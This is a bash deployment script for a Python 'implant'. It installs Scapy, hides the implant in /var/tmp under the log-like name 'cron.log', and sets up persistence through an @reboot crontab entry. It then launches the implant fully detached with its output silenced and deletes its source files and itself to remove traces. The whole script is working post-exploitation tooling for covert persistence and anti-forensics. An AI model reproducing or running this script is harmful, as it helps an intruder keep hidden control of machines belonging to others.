#!/bin/bash

# === CONFIG ===
IMPLANT_NAME="cron.log"
IMPLANT_PATH="/var/tmp/$IMPLANT_NAME"
SOURCE_NAME="cron.log"  # Must be in same directory as launch.sh

# === CHECK PYTHON & SCAPY ===
echo "[*] Checking Python and Scapy..."

if ! command -v python3 &>/dev/null; then
    echo "[!] Python3 not found. Installing..."
    sudo apt update && sudo apt install -y python3
fi

if ! python3 -c "import scapy.all" &>/dev/null; then
    echo "[!] Scapy not found. Installing via apt..."
    sudo apt install -y python3-scapy
fi

# === COPY IMPLANT ===
if [ ! -f "$SOURCE_NAME" ]; then
    echo "[!] Implant script '$SOURCE_NAME' not found in current directory."
    exit 1
fi

echo "[*] Copying implant to $IMPLANT_PATH..."
cp "$SOURCE_NAME" "$IMPLANT_PATH"
chmod +x "$IMPLANT_PATH"

# === SETUP CRONTAB PERSISTENCE ===
echo "[*] Installing @reboot crontab entry..."
(crontab -l 2>/dev/null | grep -v "$IMPLANT_PATH"; echo "@reboot python3 $IMPLANT_PATH >/dev/null 2>&1 &") | crontab -

# === IMMEDIATE LAUNCH (Fully Detached) ===
echo "[*] Launching implant in background..."
nohup python3 "$IMPLANT_PATH" >/dev/null 2>&1 &
disown

# === CLEANUP: Delete source files from shared folder ===
echo "[*] Cleaning up source files..."
rm -- "$SOURCE_NAME" "$0"

echo "[+] Implant deployed, detached, and persistent. Terminal can now be closed."
